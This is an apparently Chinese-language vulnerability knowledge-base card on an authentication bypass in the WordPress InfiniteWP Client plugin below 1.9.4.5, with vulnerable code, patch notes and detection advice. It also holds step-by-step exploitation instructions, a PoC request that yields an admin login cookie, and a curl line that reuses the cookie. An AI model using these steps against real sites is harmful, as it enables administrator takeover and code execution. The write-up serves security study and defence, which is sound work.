---
id: web-generic-auth-wordpress-infinitewp-client-add-site-cookie-bypass
title: WordPress InfiniteWP Client < 1.9.4.5：add_site/readd_site 分支跳过签名鉴权，username 参数直接 wp_set_auth_cookie 登录后台
type: scenario
domain: web
path: web/generic/auth
technique: wordpress-infinitewp-add-site-unauth-auth-cookie
tags:
- wordpress
- php
- plugin
- auth-bypass
- cookie
- set-auth-cookie
- iwp
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: InfiniteWP Client < 1.9.4.5
verification:
  verified_by: V1225
  verified_at: '2026-12-14T06:42:39+08:00'
  notes: 已对照原文全文与4张图核对：parse_request 对 add_site/readd_site 提前 return 跳过通用鉴权、set_request 按 username 直接 wp_set_auth_cookie、1.9.4.5 在 set_request 入口硬编码 return false 的补丁均与原文/图片一致；已修正原理中对 add_site 自带 openssl_verify 的表述；affected_versions 按原文 <1.9.4.5；原文未给出原始请求包，PoC 参数为按源码重构且卡内已注明
url: /docs/web/generic/auth/web-generic-auth-wordpress-infinitewp-client-add-site-cookie-bypass/
draft: false
kb_aliases:
- InfiniteWP Client 认证绕过
- iwp_action add_site
- readd_site 认证绕过
- wp_set_auth_cookie 未鉴权
- InfiniteWP 登录绕过
- username 参数直接种登录 Cookie
---

## 一句话结论

InfiniteWP Client < 1.9.4.5 把鉴权与登录逻辑拆成两段：`iwp_mmb_parse_request()` 对 `action=add_site/readd_site` 直接 return（跳过 `authenticate_message()` 签名校验），而随后执行的 `iwp_mmb_set_request()` 只要请求带 `username` 且当前未登录，就按用户名查用户并调用 `wp_set_auth_cookie()` 直接种下登录 Cookie，不做任何密码校验；攻击者只需知道管理员用户名，发送 `iwp_action=add_site&username=admin` 即可拿到后台登录 Cookie。

## 原理

- 第一段 `iwp_mmb_parse_request()`（插件主文件 `wp-content/plugins/iwp-client/init.php`）：
  ```php
  if ($action == 'add_site') {
      $params['iwp_action'] = $action;
      $iwp_mmb_core->request_params = $params;
      return;                       // 直接返回，跳过下面的通用鉴权
  } elseif ($action == 'readd_site') {
      $params['id'] = $id;
      $params['iwp_action'] = $action;
      $params['signature'] = $signature;
      $iwp_mmb_core->request_params = $params;
      return;
  }
  $auth = $iwp_mmb_core->authenticate_message($action . $id, $signature, $id);
  if ($auth === true) { /* 认证成功 */ } else { iwp_mmb_response($auth, false); }
  ```
  作者判断 `add_site/readd_site` 在各自方法中通过 `openssl_verify()` 校验 SSL 签名，因此把它们排除在通用签名校验之外属于设计；漏洞在于随后的 `iwp_mmb_set_request()` 仅凭请求中的 `username` 就签发 Cookie，与签名校验结果解耦，签名校验失败也不会阻止 set-cookie。
- 第二段 `iwp_mmb_set_request()`：
  ```php
  $params = $iwp_mmb_core->request_params;
  $action = $iwp_mmb_core->request_params['iwp_action'];
  ...
  if (isset($params['username']) && !is_user_logged_in()) {
      $user = get_user_by('login', $params['username']);
      ...
      wp_set_auth_cookie($user->ID, false, false);
      wp_set_auth_cookie($user->ID, false, true);
  }
  ```
  开发者默认"程序走到这里必然已通过前面鉴权"，所以没有再校验密码或签名。
- 两段代码对安全边界的假设不一致：parse_request 认为 add_site 有自己的签名校验，set_request 认为所有到达的请求都已鉴权。攻击者构造 `add_site` 请求即可同时满足两边假设，绕过认证。
- `wp_set_auth_cookie()` 是 WordPress 核心函数，会生成合法的 `wordpress_logged_in_*` Cookie，因此直接获得对应用户（管理员）的登录态。

## 触发条件

- 目标 WordPress 安装并启用 InfiniteWP Client < 1.9.4.5。
- 攻击者知道一个管理员用户名（不需要密码）。
- 请求时攻击者处于未登录状态（`is_user_logged_in()` 为 false），且请求能到达插件初始化流程。

## 利用步骤

1. 确认插件存在（如 `/wp-content/plugins/iwp-client/` 可访问）。
2. 获取管理员用户名（文章作者页、REST API `/wp-json/wp/v2/users`、登录/找回密码提示等）。
3. 发送带 `iwp_action=add_site` 与 `username=<管理员用户名>` 的请求；插件解析请求并在响应中 `Set-Cookie`。
4. 携带返回的 `wordpress_logged_in_*` Cookie 访问 `/wp-admin/`，确认以管理员身份登录。
5. 后台权限可进一步改插件/主题代码或安装恶意插件获取代码执行。

## PoC

```http
POST /wp-admin/ HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

iwp_action=add_site&username=admin
```

```http
HTTP/1.1 200 OK
Set-Cookie: wordpress_logged_in_<hash>=admin|<expiry>|<token>|<hmac>; path=/; ...
```

```bash
# 用响应中的 Cookie 访问后台
curl -s -b 'wordpress_logged_in_<hash>=admin|<expiry>|<token>|<hmac>' http://target/wp-admin/
```

## 变体与关联

- 变体：`readd_site` 与 `add_site` 同样被排除在通用签名校验之外，补丁同时覆盖两者。
- 补丁方式：1.9.4.5 在 `iwp_mmb_set_request()` 函数开头（set-cookie 之前）硬编码判断 `if ($action == 'add_site' || $action == 'readd_site') { return false; }`。
- 关联：[[web-generic-auth-wordpress-rest-route-missing-permission-callback]]（同为 WordPress 插件权限校验缺失）；[[web-generic-auth-wordpress-profile-builder-email-leading-space-autologin-takeover]]（登录态签发逻辑缺陷导致接管）。
- 边界：需要知道管理员用户名；文章未给出原始请求包，PoC 的参数名按源码解析逻辑重构；目标升级到 1.9.4.5+ 后无效。

## 检测与防御

- 修复：升级 InfiniteWP Client 到 1.9.4.5+；在 set-cookie 前统一校验请求来源与签名。
- 设计：鉴权与登录态签发合并到同一逻辑/中间件，任何会话签发前都做同样的校验，避免"前面已鉴权"的隐含假设。
- 检测：监控对 WordPress 的异常 POST（`iwp_action=add_site/readd_site` 且带 `username`）；出现没有经过登录请求却返回 `Set-Cookie: wordpress_logged_in_*` 的响应；同一 IP 短时间内枚举用户名后立即出现管理员 Cookie。
- 加固：限制管理员用户名可枚举性；后台启用二次认证与登录告警。
